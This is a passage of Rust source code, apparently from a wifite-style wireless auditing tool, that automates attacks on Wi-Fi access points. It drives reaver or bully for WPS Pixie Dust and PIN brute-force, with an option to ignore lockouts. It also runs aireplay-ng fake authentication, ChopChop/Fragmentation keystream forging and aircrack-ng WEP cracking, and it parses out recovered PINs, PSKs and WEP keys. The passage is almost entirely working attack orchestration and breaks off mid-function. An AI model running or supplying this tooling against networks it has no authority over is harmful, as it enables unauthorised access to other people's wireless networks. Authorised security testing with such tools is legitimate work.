                fields.push(cur.trim().to_string());
                cur.clear();
            }
            _ => cur.push(c),
        }
    }
    fields.push(cur.trim().to_string());
    fields
}

fn is_mac_address(text: &str) -> bool {
    let t = text.trim();
    t.len() == 17
        && t.chars().enumerate().all(|(i, c)| {
            if i % 3 == 2 {
                c == ':'
            } else {
                c.is_ascii_hexdigit()
            }
        })
}

/// Parse airodump-ng CSV output (target row gives `# IV` and clients rows give
/// associated station MACs for the target).
pub fn parse_airodump_csv(content: &str, target_bssid: &str) -> AirodumpStats {
    let target = target_bssid.trim().to_ascii_uppercase();
    let mut stats = AirodumpStats::default();
    let mut in_targets = true;
    let mut in_clients = false;
    for raw_line in content.lines() {
        let line = raw_line.replace('\0', "");
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let fields = split_csv_line(trimmed);
        if fields.is_empty() {
            continue;
        }
        let first = fields[0].trim();
        if first.eq_ignore_ascii_case("BSSID") {
            in_targets = true;
            in_clients = false;
            continue;
        }
        if first.eq_ignore_ascii_case("Station MAC") {
            in_targets = false;
            in_clients = true;
            continue;
        }
        if in_targets && fields.len() >= 14 {
            if first.eq_ignore_ascii_case(&target) {
                stats.found = true;
                stats.channel = fields[3].trim().parse::<i32>().ok();
                stats.privacy = fields[5].trim().to_string();
                stats.cipher = fields[6].trim().to_string();
                stats.ivs = fields[10].trim().parse::<u32>().unwrap_or(0);
                stats.essid = fields[13].trim().to_string();
            }
        } else if in_clients && fields.len() >= 6 {
            let bssid = fields[5].trim();
            let station = first.trim().to_ascii_uppercase();
            if bssid.eq_ignore_ascii_case(&target)
                && is_mac_address(&station)
                && !stats.clients.contains(&station)
            {
                stats.clients.push(station);
            }
        }
    }
    stats
}

fn read_stats(csv_path: &Path, bssid: &str) -> AirodumpStats {
    std::fs::read_to_string(csv_path)
        .map(|content| parse_airodump_csv(&content, bssid))
        .unwrap_or_default()
}

fn find_latest_with_ext(dir: &Path, ext: &str) -> Option<PathBuf> {
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
        .ok()?
        .flatten()
        .map(|entry| entry.path())
        .filter(|path| {
            path.is_file()
                && path
                    .extension()
                    .and_then(|e| e.to_str())
                    .is_some_and(|e| e.eq_ignore_ascii_case(ext))
        })
        .collect();
    files.sort();
    // Prefer the newest mtime, falling back to lexicographic order.
    files.sort_by_key(|path| {
        std::fs::metadata(path)
            .and_then(|m| m.modified())
            .ok()
            .map(|t| t.duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_millis())
            .unwrap_or(0)
    });
    files.pop()
}

fn find_latest_ivs(dir: &Path) -> Option<PathBuf> {
    find_latest_with_ext(dir, "ivs")
}

fn find_latest_xor(dir: &Path) -> Option<PathBuf> {
    find_latest_with_ext(dir, "xor")
}

/// Parse the raw hex key file written by `aircrack-ng -a 1 -l <file>` into a
/// colon-separated hex key and (when printable) the ASCII passphrase.
pub fn parse_aircrack_key_hex(raw: &str) -> Option<(String, Option<String>)> {
    let clean: String = raw
        .chars()
        .filter(|c| c.is_ascii_hexdigit())
        .map(|c| c.to_ascii_uppercase())
        .collect();
    if clean.len() < 10 || clean.len() % 2 != 0 {
        return None;
    }
    let bytes: Vec<u8> = (0..clean.len())
        .step_by(2)
        .filter_map(|i| u8::from_str_radix(&clean[i..i + 2], 16).ok())
        .collect();
    if bytes.len() != clean.len() / 2 {
        return None;
    }
    let hex = bytes
        .iter()
        .map(|b| format!("{:02X}", b))
        .collect::<Vec<_>>()
        .join(":");
    let ascii = bytes
        .iter()
        .all(|&b| (32..=126).contains(&b))
        .then(|| bytes.iter().map(|&b| b as char).collect::<String>());
    Some((hex, ascii))
}

fn read_and_parse_key(path: &Path) -> Option<(String, Option<String>)> {
    let raw = std::fs::read_to_string(path).ok()?;
    if raw.trim().is_empty() {
        return None;
    }
    parse_aircrack_key_hex(&raw)
}

/// Parsed WPS tool output (covers both Reaver and Bully output formats).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct WpsParseResult {
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub ssid: Option<String>,
    pub state: String,
    pub locked: bool,
    pub failure: Option<String>,
    pub attempts: u32,
    pub percent: f32,
    pub first_half_pin: Option<String>,
}

pub fn parse_wps_output(text: &str) -> WpsParseResult {
    let clean = strip_ansi(text).replace('\r', "\n");
    let mut out = WpsParseResult::default();

    // PIN patterns: Reaver ("WPS PIN: '12345678'", "WPS pin:    12345678"),
    // Bully ("Pin is '12345678', key is '...'", "PIN : '12345678'",
    // "[Pixie-Dust] PIN FOUND: '12345678'").
    let pin_patterns = [
        r"(?i)WPS\s+pin:\s*'?(\d{4,8})'?",
        r"(?i)PIN\s+FOUND:\s*'?(\d{4,8})'?",
        r"(?i)Pin is '(\d{4,8})'",
        r"(?im)^\s*PIN\s*:\s*'?(\d{4,8})'?\s*$",
    ];
    for pattern in pin_patterns {
        if let Ok(re) = Regex::new(pattern) {
            if let Some(caps) = re.captures(&clean) {
                out.pin = Some(caps[1].to_string());
                break;
            }
        }
    }

    // PSK patterns: Reaver "WPA PSK: 'password'", Bully "key is 'password'" /
    // "KEY : 'password'".
    let psk_patterns = [
        r"(?i)WPA PSK:\s*'([^']+)'",
        r"(?i)key is '([^']+)'",
        r"(?im)^\s*KEY\s*:\s*'([^']+)'\s*$",
    ];
    for pattern in psk_patterns {
        if let Ok(re) = Regex::new(pattern) {
            if let Some(caps) = re.captures(&clean) {
                let value = caps[1].trim();
                if !value.is_empty() {
                    out.psk = Some(value.to_string());
                    break;
                }
            }
        }
    }

    if let Ok(re) = Regex::new(r"AP SSID:\s*'([^']*)'") {
        if let Some(caps) = re.captures(&clean) {
            out.ssid = Some(caps[1].to_string());
        }
    }
    if out.ssid.is_none() {
        if let Ok(re) = Regex::new(r"Associated with [\dA-Fa-f:]+ \(ESSID: ([^)]+)\)") {
            if let Some(caps) = re.captures(&clean) {
                out.ssid = Some(caps[1].trim().to_string());
            }
        }
    }

    // Last non-empty line is the current state for the UI.
    out.state = clean
        .lines()
        .rev()
        .map(str::trim)
        .find(|line| !line.is_empty())
        .map(|line| line.chars().take(140).collect::<String>())
        .unwrap_or_default();

    let lower = clean.to_ascii_lowercase();
    if lower.contains("wps pin not found")
        || lower.contains("failed to recover wps pin")
        || lower.contains("pixie-dust failed")
        || lower.contains("pixiewps failed")
    {
        out.failure = Some("WPS pin not found (Pixie Dust failed)".into());
    }
    out.locked = lower.contains("detected ap rate limiting")
        || lower.contains("ap requested deauth")
        || lower.contains("wps lockout reported")
        || lower.contains("rate-limited by ap")
        || lower.contains("wps lock-out")
        || lower.contains("wps locked");

    // Attempt counters: Reaver "Trying pin \"12345670\"" /
    // Bully "Run time 00:01:23, pins tested 42".
    let mut attempts = 0u32;
    if let Ok(re) = Regex::new(r#"Trying pin \"(\d+)\""#) {
        attempts = re.find_iter(&clean).count() as u32;
    }
    if let Ok(re) = Regex::new(r"(?i)pins tested (\d+)") {
        if let Some(caps) = re.captures(&clean) {
            if let Ok(n) = caps[1].parse::<u32>() {
                attempts = attempts.max(n);
            }
        }
    }
    out.attempts = attempts;

    if let Ok(re) = Regex::new(r"([\d.]+)%\s+complete") {
        if let Some(caps) = re.captures_iter(&clean).last() {
            out.percent = caps[1].parse::<f32>().unwrap_or(0.0);
        }
    }

    // First-half PIN progress when M6 is observed.
    let last_pin = Regex::new(r#"(?i)(?:Trying pin \"(\d+)\"|Next pin '(\d+)')"#)
        .ok()
        .and_then(|re| re.captures_iter(&clean).last())
        .and_then(|caps| {
            caps.get(1)
                .or_else(|| caps.get(2))
                .map(|m| m.as_str().to_string())
        });
    let m6_detected = lower.contains("sending m6")
        || lower.contains("tx( m6 )")
        || lower.contains("m6 message");
    if m6_detected {
        if let Some(pin) = last_pin {
            if pin.len() >= 4 {
                out.first_half_pin = Some(pin[..4].to_string());
            }
        }
    }

    out
}

/// Parse EAPOL 4-way message numbers for a target BSSID from `tshark -r cap -n -Y eapol`.
/// Ported from wifite's `Tshark._build_target_client_handshake_map`.
pub fn parse_tshark_messages(output: &str, bssid: &str) -> Vec<u8> {
    let target = bssid.trim().to_ascii_lowercase();
    let Ok(re) = Regex::new(
        r"(?i)([0-9a-f]{2}(?::[0-9a-f]{2}){5}).*?([0-9a-f]{2}(?::[0-9a-f]{2}){5}).*?Message\s+(\d)\s+of\s+4",
    ) else {
        return Vec::new();
    };
    let mut seen = std::collections::BTreeSet::new();
    for line in strip_ansi(output).lines() {
        if let Some(caps) = re.captures(line) {
            let src = caps[1].to_ascii_lowercase();
            let dst = caps[2].to_ascii_lowercase();
            let Ok(msg) = caps[3].parse::<u8>() else {
                continue;
            };
            // Odd messages are AP→STA (src is AP); even are STA→AP (dst is AP).
            let ap = if msg % 2 == 1 { src } else { dst };
            if !target.is_empty() && ap != target {
                continue;
            }
            if (1..=4).contains(&msg) {
                seen.insert(msg);
            }
        }
    }
    seen.into_iter().collect()
}

/// Validate a captured handshake with tshark (wifite-style real 4-way check).
/// Returns `(complete, messages_seen)` or `None` when tshark is unavailable.
pub fn validate_handshake_with_tshark(
    capture_path: &Path,
    bssid: &str,
) -> Option<(bool, Vec<u8>)> {
    if !external_audit::command_exists("tshark") || !capture_path.is_file() {
        return None;
    }
    let cap = capture_path.to_string_lossy().to_string();
    let (_, stdout, stderr) = external_audit::run_capture(
        "tshark",
        &["-r", &cap, "-n", "-Y", "eapol"],
        Duration::from_secs(25),
    )
    .ok()?;
    let messages = parse_tshark_messages(&format!("{}\n{}", stdout, stderr), bssid);
    let complete = (messages.contains(&1) && messages.contains(&2))
        || (messages.contains(&2) && messages.contains(&3));
    Some((complete, messages))
}

/// Validate a captured handshake with `cowpatty -r <cap> -s <ssid> -c`
/// (wifite-style "is it a real 4-way handshake?" check). Returns `None` when
/// cowpatty is unavailable or the SSID is unknown.
pub fn validate_handshake_with_cowpatty(capture_path: &Path, essid: &str) -> Option<bool> {
    let essid = essid.trim();
    if essid.is_empty()
        || !external_audit::command_exists("cowpatty")
        || !capture_path.is_file()
    {
        return None;
    }
    let cap = capture_path.to_string_lossy().to_string();
    let (ok, stdout, stderr) = external_audit::run_capture(
        "cowpatty",
        &["-r", &cap, "-s", essid, "-c"],
        Duration::from_secs(20),
    )
    .ok()?;
    let text = format!("{}\n{}", stdout, stderr).to_ascii_lowercase();
    Some(ok && text.contains("collected all necessary data"))
}

// ─────────────────────────────────────────────────
// WPS runner
// ─────────────────────────────────────────────────

pub struct WpsAttackParams {
    pub interface: String,
    pub bssid: String,
    pub essid: String,
    pub channel: Option<u16>,
    pub attack_id: String,
    pub tool: String,
    pub pixie_timeout: Duration,
    pub ignore_locks: bool,
    pub session_dir: PathBuf,
}

fn reaver_supports_pixie() -> bool {
    if !external_audit::command_exists("reaver") {
        return false;
    }
    external_audit::run_capture("reaver", &["-h"], Duration::from_secs(3))
        .map(|(_, out, err)| format!("{}{}", out, err).contains("--pixie-dust"))
        .unwrap_or(false)
}

fn resolve_wps_tool(preference: &str, pixie: bool) -> Result<&'static str, String> {
    let reaver_installed = external_audit::command_exists("reaver");
    let bully_installed = external_audit::command_exists("bully");
    let reaver_ok = reaver_installed && (!pixie || reaver_supports_pixie());
    match preference.trim().to_ascii_lowercase().as_str() {
        "reaver" => {
            if !reaver_installed {
                return Err("reaver is not installed (sudo apt install reaver).".into());
            }
            if pixie && !reaver_supports_pixie() {
                return Err(
                    "reaver does not support Pixie Dust (--pixie-dust); use tool 'auto'/'bully' or upgrade reaver."
                        .into(),
                );
            }
            Ok("reaver")
        }
        "bully" => {
            if !bully_installed {
                return Err("bully is not installed (sudo apt install bully).".into());
            }
            Ok("bully")
        }
        _ => {
            if reaver_ok {
                Ok("reaver")
            } else if bully_installed {
                Ok("bully")
            } else if !reaver_installed && !bully_installed {
                Err("Neither reaver nor bully is installed (sudo apt install reaver bully).".into())
            } else {
                Err(
                    "Pixie Dust needs reaver with --pixie-dust support or bully; install/upgrade one of them."
                        .into(),
                )
            }
        }
    }
}

fn wps_progress_message(
    pixie: bool,
    tool: &str,
    parsed: &WpsParseResult,
    elapsed: Duration,
    pixie_timeout: Duration,
) -> String {
    let mode = if pixie {
        "Pixie Dust"
    } else {
        "WPS PIN brute-force"
    };
    let mut parts = vec![format!("[{}] {}", tool, mode)];
    if pixie {
        let remaining = pixie_timeout.saturating_sub(elapsed).as_secs();
        parts.push(format!("{}s left", remaining));
    } else {
        parts.push(format!("{}s elapsed", elapsed.as_secs()));
    }
    if parsed.percent > 0.0 {
        parts.push(format!("{:.2}%", parsed.percent));
    }
    if parsed.attempts > 0 {
        parts.push(format!("{} PINs tried", parsed.attempts));
    }
    if let Some(ref first) = parsed.first_half_pin {
        parts.push(format!("first 4 digits {}", first));
    }
    if parsed.locked {
        parts.push("rate-limited/locked".into());
    }
    if !parsed.state.is_empty() {
        parts.push(parsed.state.clone());
    }
    parts.join(" · ")
}

/// Run a WPS attack (Pixie Dust or online PIN brute-force) with Reaver or Bully.
pub fn run_wps_attack<F>(
    params: &WpsAttackParams,
    stop_flag: Arc<AtomicBool>,
    mut on_progress: F,
) -> AttackOutcome
where
    F: FnMut(AttackProgress),
{
    let attack_id = canonical_attack_id(&params.attack_id).unwrap_or_else(|| WPS_PIN.into());
    let pixie = attack_id == WPS_PIXIE;
    let label = if pixie {
        "Pixie Dust"
    } else {
        "WPS PIN brute-force"
    };

    let tool = match resolve_wps_tool(&params.tool, pixie) {
        Ok(tool) => tool,
        Err(reason) => return AttackOutcome::failure(&attack_id, reason),
    };

    let mut args = if tool == "reaver" {
        let session_path = params.session_dir.join("reaver.wpc");
        let _ = std::fs::create_dir_all(&params.session_dir);
        let _ = std::fs::remove_file(&session_path);
        let mut a = build_reaver_command(
            &params.interface,
            &params.bssid,
            params.channel,
            pixie,
            params.ignore_locks,
            Some(&session_path.to_string_lossy()),
        );
        if external_audit::command_exists("stdbuf") {
            a = ["stdbuf", "-oL", "-eL"].into_iter().map(String::from).chain(a).collect();
        }
        a
    } else {
        let mut a = build_bully_command(
            &params.interface,
            &params.bssid,
            params.channel,
            pixie,
            params.ignore_locks,
        );
        if external_audit::command_exists("stdbuf") {
            a = ["stdbuf", "-o0"].into_iter().map(String::from).chain(a).collect();
        }
        a
    };
    debug!("Launching WPS attack: {}", args.join(" "));
    // Keep `args[0]` valid for clearer error messages.
    if args.is_empty() {
        args.push(tool.to_string());
    }

    let mut cmd = command_from_args(&args);
    let _ = std::fs::create_dir_all(&params.session_dir);
    cmd.current_dir(&params.session_dir);
    let mut child = match ManagedChild::spawn(&mut cmd, tool) {
        Ok(c) => c,
        Err(e) => return AttackOutcome::failure(&attack_id, e.to_string()),
    };

    on_progress(AttackProgress {
        phase: "setup".into(),
        progress: 0.05,
        message: format!(
            "{} on {} ({}) using {} — channel {}",
            label,
            params.essid,
            params.bssid,
            tool,
            params
                .channel
                .map(|c| c.to_string())
                .unwrap_or_else(|| "auto".into())
        ),
        ..Default::default()
    });

    let started = Instant::now();
    let mut last_emit = Instant::now() - Duration::from_secs(1);
    let mut pin_found: Option<String> = None;
    let mut pin_found_at: Option<Instant> = None;
    let mut psk_found: Option<String> = None;
    let mut exit_status: Option<ExitStatus> = None;
    let psk_grace = if tool == "bully" {
        Duration::from_secs(5)
    } else {
        Duration::from_secs(6)
    };

    loop {
        if stop_flag.load(Ordering::Relaxed) {
            child.terminate(Duration::from_millis(400));
            return AttackOutcome {
                attack_id: attack_id.clone(),
                attack_name: attack_name_for(&attack_id),
                success: false,
                message: format!("{} stopped.", label),
                wps_pin: pin_found,
                wps_psk: psk_found,
                ..Default::default()
            };
        }

        if exit_status.is_none() {
            match child.try_wait() {
                Ok(Some(status)) => {
                    exit_status = Some(status);
                    // Drain stdout/stderr fully before parsing the final output
                    // so a PIN/PSK printed just before exit is never missed.
                    child.join_readers();
                }
                Ok(None) => {}
                Err(_) => {}
            }
        }

        let log = child.snapshot();
        let parsed = parse_wps_output(&log);
        if pin_found.is_none() && parsed.pin.is_some() {
            pin_found = parsed.pin.clone();
            pin_found_at = Some(Instant::now());
            on_progress(AttackProgress {
                phase: "capturing".into(),
                progress: 0.9,
                message: format!(
                    "[{}] {} — WPS PIN recovered: {} (fetching PSK…)",
                    tool,
                    label,
                    pin_found.as_deref().unwrap_or("")
                ),
                pin: pin_found.clone(),
                psk: psk_found.clone(),
                ..Default::default()
            });
        }
        if psk_found.is_none() && parsed.psk.is_some() {
            psk_found = parsed.psk.clone();
        }

        // Success: PIN and PSK, or PIN with a short grace period for the PSK
        // (reaver may not print the PSK; wifite treats PIN recovery as success).
        let pin_or_psk_ready = if pin_found.is_some() {
            psk_found.is_some()
                || exit_status.is_some()
                || pin_found_at
                    .map(|t| t.elapsed() >= psk_grace)
                    .unwrap_or(false)
        } else {
            psk_found.is_some()
        };
        if pin_or_psk_ready {
            child.terminate(Duration::from_millis(400));
            let pin = pin_found.clone();
            let psk = psk_found.clone();
            let message = match (&pin, &psk) {
                (Some(pin), Some(psk)) => format!(
                    "{} cracked WPS via {} — PIN {} · PSK {}",
                    label, tool, pin, psk
                ),
                (Some(pin), None) => {
                    format!("{} cracked WPS via {} — PIN {}", label, tool, pin)
                }
                (None, Some(psk)) => {
                    format!("{} recovered WPS PSK via {} — {}", label, tool, psk)
                }
                _ => format!("{} succeeded via {}", label, tool),
            };
            info!("{}", message);
            return AttackOutcome {
                attack_id: attack_id.clone(),
                attack_name: attack_name_for(&attack_id),
                success: true,
                message,
                wps_pin: pin,
                wps_psk: psk,
                ..Default::default()
            };
        }

        // Failure paths (before process exit) — only when we haven't found a PIN.
        if pin_found.is_none() {
            if parsed.locked && !params.ignore_locks {
                child.terminate(Duration::from_millis(300));
                return AttackOutcome::failure(
                    &attack_id,
                    format!(
                        "AP is rate-limiting/locked WPS ({}). Try again later or enable 'ignore locks'.",
                        if parsed.state.is_empty() {
                            "WPS lockout"
                        } else {
                            parsed.state.as_str()
                        }
                    ),
                );
            }
            if let Some(failure) = &parsed.failure {
                child.terminate(Duration::from_millis(300));
                return AttackOutcome::failure(&attack_id, failure.clone());
            }
            if let Ok(re) = Regex::new(r"(?i)WPS transaction failed") {
                if re.find_iter(&strip_ansi(&log)).count() >= 100 {
                    child.terminate(Duration::from_millis(300));
                    return AttackOutcome::failure(
                        &attack_id,
                        "Too many WPS transaction failures (100+) — aborting attack.",
                    );
                }
            }
            if pixie && started.elapsed() >= params.pixie_timeout {
                child.terminate(Duration::from_millis(300));
                return AttackOutcome::failure(
                    &attack_id,
                    format!(
                        "Pixie Dust timed out after {}s — falling back to online PIN brute-force if selected.",
                        params.pixie_timeout.as_secs()
                    ),
                );
            }
        }

        if let Some(status) = exit_status {
            let tail = child.tail(300);
            let reason = parsed.failure.clone().unwrap_or_else(|| {
                if tail.is_empty() {
                    format!("{} exited (code {}) without recovering a WPS PIN", tool, status.code().unwrap_or(-1))
                } else {
                    format!("{} exited without a WPS PIN: {}", tool, tail)
                }
            });
            return AttackOutcome::failure(&attack_id, reason);
        }

        if last_emit.elapsed() >= Duration::from_millis(700) {
            let progress = if pixie {
                (0.08 + 0.82 * (started.elapsed().as_secs_f32() / params.pixie_timeout.as_secs_f32().max(1.0))).clamp(0.08, 0.9)
            } else if parsed.percent > 0.0 {
                (0.08 + 0.82 * (parsed.percent / 100.0)).clamp(0.08, 0.92)
            } else {
                (0.1 + (parsed.attempts as f32 / 20_000.0).min(0.4)).clamp(0.1, 0.5)
            };
            on_progress(AttackProgress {
                phase: "capturing".into(),
                progress,
                message: wps_progress_message(pixie, tool, &parsed, started.elapsed(), params.pixie_timeout),
                attempt: Some(parsed.attempts.max(1)),
                pin: pin_found.clone(),
                psk: psk_found.clone(),
                ..Default::default()
            });
            last_emit = Instant::now();
        }

        std::thread::sleep(Duration::from_millis(200));
    }
}

// ─────────────────────────────────────────────────
// WEP runner
// ─────────────────────────────────────────────────

pub struct WepAttackParams {
    pub interface: String,
    pub bssid: String,
    pub essid: String,
    pub channel: Option<u16>,
    pub attack_id: String,
    pub pps: u32,
    pub iv_threshold: u32,
    pub timeout: Duration,
    pub crack_restart: Duration,
    pub stale_restart: Duration,
    pub workdir: PathBuf,
}

fn try_fakeauth(
    interface: &str,
    bssid: &str,
    essid: &str,
    stop_flag: &AtomicBool,
) -> bool {
    let args = build_fakeauth_command(
        interface,
        bssid,
        if essid.trim().is_empty() {
            None
        } else {
            Some(essid)
        },
    );
    let mut cmd = command_from_args(&args);
    cmd.current_dir(std::env::temp_dir());
    let Ok(mut child) = ManagedChild::spawn(&mut cmd, "aireplay-ng fakeauth") else {
        return false;
    };
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        if stop_flag.load(Ordering::Relaxed) {
            child.terminate(Duration::from_millis(200));
            return false;
        }
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) => {}
            Err(_) => break,
        }
        if Instant::now() >= deadline {
            child.terminate(Duration::from_millis(200));
            break;
        }
        std::thread::sleep(Duration::from_millis(80));
    }
    child.join_readers();
    let log = child.snapshot().to_ascii_lowercase();
    log.contains("association successful") || log.contains("authentication successful")
}

pub fn run_wep_attack<F>(
    params: &WepAttackParams,
    stop_flag: Arc<AtomicBool>,
    mut on_progress: F,
) -> AttackOutcome
where
    F: FnMut(AttackProgress),
{
    let attack_id =
        canonical_attack_id(&params.attack_id).unwrap_or_else(|| params.attack_id.clone());
    let attack_label = attack_name_for(&attack_id);

    let missing: Vec<&str> = ["airodump-ng", "aireplay-ng", "aircrack-ng"]
        .into_iter()
        .filter(|program| !external_audit::command_exists(program))
        .collect();
    if !missing.is_empty() {
        return AttackOutcome::failure(
            &attack_id,
            format!(
                "Missing required WEP tool(s): {}. Install aircrack-ng (sudo apt install aircrack-ng).",
                missing.join(", ")
            ),
        );
    }
    if matches!(attack_id.as_str(), CHOPCHOP | FRAGMENTATION)
        && !external_audit::command_exists("packetforge-ng")
    {
        return AttackOutcome::failure(
            &attack_id,
            "packetforge-ng is required for ChopChop/Fragmentation replay (install aircrack-ng).",
        );
    }
    if let Err(e) = std::fs::create_dir_all(&params.workdir) {
        return AttackOutcome::failure(
            &attack_id,
            format!("Could not create WEP work directory: {}", e),
        );
    }

    let prefix = params.workdir.join("airodump");
    let csv_path = PathBuf::from(format!("{}-01.csv", prefix.display()));
    let airodump_args = build_airodump_command(
        &params.interface,
        &params.bssid,
        params.channel,
        &prefix.to_string_lossy(),
    );
    debug!("Launching airodump-ng: {}", airodump_args.join(" "));
    let mut airodump_cmd = command_from_args(&airodump_args);
    airodump_cmd.current_dir(&params.workdir);
    let mut airodump = match ManagedChild::spawn(&mut airodump_cmd, "airodump-ng") {
        Ok(child) => child,
        Err(e) => return AttackOutcome::failure(&attack_id, e.to_string()),
    };

    let total_started = Instant::now();
    let mut last_emit = Instant::now() - Duration::from_secs(1);
    let mut stats;
    let wait_deadline = Instant::now() + Duration::from_secs(20);
    loop {
        if stop_flag.load(Ordering::Relaxed) {
            return AttackOutcome {
                attack_id: attack_id.clone(),
                attack_name: attack_label,
                success: false,
                message: "WEP attack stopped while waiting for target.".into(),
                ..Default::default()
            };
        }
        stats = read_stats(&csv_path, &params.bssid);
        if stats.found || Instant::now() >= wait_deadline {
            break;
        }
        if let Ok(Some(status)) = airodump.try_wait() {
            return AttackOutcome::failure(
                &attack_id,
                format!(
                    "airodump-ng exited early ({}): {}",
                    status
                        .code()
                        .map(|c| c.to_string())
                        .unwrap_or_else(|| "signal".into()),
                    airodump.tail(300)
                ),
            );
        }
        if last_emit.elapsed() >= Duration::from_millis(700) {
            on_progress(AttackProgress {
                phase: "setup".into(),
                progress: 0.06,
                message: format!(
                    "{}: waiting for {} to appear in airodump-ng scan…",
                    attack_label, params.bssid
                ),
                ..Default::default()
            });
            last_emit = Instant::now();
        }
        std::thread::sleep(Duration::from_millis(80));
    }

    let target_essid = if !stats.essid.trim().is_empty() {
        stats.essid.clone()
    } else {
        params.essid.clone()
    };
    let mut client_mac: Option<String> = stats.clients.first().cloned();
    if stats.found {
        on_progress(AttackProgress {
            phase: "setup".into(),
            progress: 0.09,
            message: format!(
                "Target {} seen on CH {} ({}) — {} associated client(s)",
                params.bssid,
                stats
                    .channel
                    .filter(|&c| c > 0)
                    .map(|c| c.to_string())
                    .unwrap_or_else(|| "?".into()),
                stats.privacy,
                stats.clients.len()
            ),
            clients: stats.clients.clone(),
            ..Default::default()
        });
    }

    // Fake authentication (one-shot), then a keeper process while attacking.
    on_progress(AttackProgress {
        phase: "setup".into(),
        progress: 0.11,
        message: format!("{}: attempting fake authentication with {}…", attack_label, params.bssid),
        clients: stats.clients.clone(),
        ..Default::default()
    });
    let fakeauth_ok = try_fakeauth(&params.interface, &params.bssid, &target_essid, &stop_flag);
    let own_mac = external_audit::interface_mac(&params.interface);
    if fakeauth_ok {
        if let Some(ref own) = own_mac {
            client_mac = Some(own.clone());
        }
    }
    let mut fakeauth_keeper: Option<ManagedChild> = None;
    if fakeauth_ok {
        let keeper_args = build_fakeauth_keeper_command(
            &params.interface,
            &params.bssid,
            if target_essid.trim().is_empty() {
                None
            } else {
                Some(&target_essid)
            },
        );
        let mut keeper_cmd = command_from_args(&keeper_args);
        keeper_cmd.current_dir(&params.workdir);
        fakeauth_keeper = ManagedChild::spawn(&mut keeper_cmd, "aireplay-ng fakeauth").ok();
    }

    let mut current_attack_id = attack_id.clone();
    let mut xor_phase = matches!(attack_id.as_str(), CHOPCHOP | FRAGMENTATION);
    let mut aireplay: Option<ManagedChild> = None;
    let mut forged_cap: Option<PathBuf> = None;
    let mut aircrack: Option<ManagedChild> = None;
    let mut aircrack_started: Option<Instant> = None;
    let key_path = params.workdir.join("wepkey.txt");
    let mut last_aircrack_ivs: u32 = 0;
    let mut total_ivs: u32 = stats.ivs;
    let mut last_ivs_seen: u32 = stats.ivs;
    let mut last_iv_change = Instant::now();
    let mut ivs_path: Option<PathBuf> = find_latest_ivs(&params.workdir);
    let mut premature_exit: Option<String> = None;
    let mut final_note: Option<String> = None;
    let crack_respawn_step = (params.iv_threshold / 10).max(500);

    loop {
        if stop_flag.load(Ordering::Relaxed) {
            break;
        }
        if total_started.elapsed() >= params.timeout {
            break;
        }

        let cur_stats = read_stats(&csv_path, &params.bssid);
        if cur_stats.ivs > total_ivs {
            total_ivs = cur_stats.ivs;
        }
        if client_mac.is_none() {
            if let Some(first) = cur_stats.clients.first() {
                client_mac = Some(first.clone());
            }
        }
        if total_ivs > last_ivs_seen {
            last_ivs_seen = total_ivs;
            last_iv_change = Instant::now();
        }
        if let Some(path) = find_latest_ivs(&params.workdir) {
            ivs_path = Some(path);
        }

        // Cracked key file appeared?
        if let Some((hex, ascii)) = read_and_parse_key(&key_path) {
            drop(aireplay.take());
            drop(aircrack.take());
            drop(fakeauth_keeper.take());
            let ivs_out = total_ivs;
            let path_out = ivs_path.as_ref().map(|p| p.to_string_lossy().to_string());
            return AttackOutcome {
                attack_id: attack_id.clone(),
                attack_name: attack_label.clone(),
                success: true,
                message: format!(
                    "{} cracked the WEP key after {} IVs — {}",
                    attack_label, ivs_out, hex
                ),
                key_hex: Some(hex),
                key_ascii: ascii,
                ivs_path: path_out,
                ivs_count: Some(ivs_out),
                ..Default::default()
            };
        }

        // Manage the background aircrack-ng process.
        let mut aircrack_exited = false;
        if let Some(ref mut proc) = aircrack {
            match proc.try_wait() {
                Ok(Some(_)) | Err(_) => aircrack_exited = true,
                Ok(None) => {}
            }
            if !aircrack_exited {
                if let Some(started_at) = aircrack_started {
                    if started_at.elapsed() >= params.crack_restart
                        && total_ivs > last_aircrack_ivs
                    {
                        proc.terminate(Duration::from_millis(300));
                        aircrack_exited = true;
                        debug!("Restarting aircrack-ng with more IVs in {} ({} IVs)", attack_label, total_ivs);
                    }
                }
            }
        }
        if aircrack_exited {
            drop(aircrack.take());
            aircrack_started = None;
        }
        let next_crack_at = if last_aircrack_ivs == 0 {
            params.iv_threshold
        } else {
            last_aircrack_ivs.saturating_add(crack_respawn_step)
        };
        if aircrack.is_none() && total_ivs >= next_crack_at {
            if let Some(ref ivs_file) = ivs_path {
                let _ = std::fs::remove_file(&key_path);
                let args = build_aircrack_wep_command(
                    &key_path.to_string_lossy(),
                    &ivs_file.to_string_lossy(),
                );
                let mut cmd = command_from_args(&args);
                cmd.current_dir(&params.workdir);
                match ManagedChild::spawn(&mut cmd, "aircrack-ng") {
                    Ok(child) => {
                        aircrack = Some(child);
                        aircrack_started = Some(Instant::now());
                        last_aircrack_ivs = total_ivs;
                        on_progress(AttackProgress {
                            phase: "cracking".into(),
                            progress: 0.85,
                            message: format!(
                                "{}: IV threshold reached ({} IVs) — aircrack-ng cracking {}…",
                                attack_label,
                                total_ivs,
                                ivs_file.display()
                            ),
                            attempt: Some(1),
                            ivs: Some(total_ivs),
                            ivs_path: Some(ivs_file.to_string_lossy().to_string()),
                            clients: cur_stats.clients.clone(),
                            ..Default::default()
                        });
                    }
                    Err(e) => {
                        final_note = Some(format!("aircrack-ng failed to start: {}", e));
                    }
                }
            }
        }

        if xor_phase {
            // ChopChop / Fragmentation: wait for aireplay-ng to emit a .xor
            // keystream file, forge it with packetforge-ng, then replay ARP.
            if aireplay.is_none() {
                let args = match build_aireplay_command(
                    &params.interface,
                    &params.bssid,
                    &current_attack_id,
                    params.pps,
                    client_mac.as_deref(),
                    None,
                ) {
                    Ok(args) => args,
                    Err(reason) => return AttackOutcome::failure(&attack_id, reason),
                };
                let mut cmd = command_from_args(&args);
                cmd.current_dir(&params.workdir);
                match ManagedChild::spawn(&mut cmd, "aireplay-ng") {
                    Ok(child) => {
                        aireplay = Some(child);
                        last_iv_change = Instant::now();
                        on_progress(AttackProgress {
                            phase: "capturing".into(),
                            progress: 0.12,
                            message: format!(
                                "{}: waiting for aireplay-ng to capture a packet and generate keystream (.xor)…",
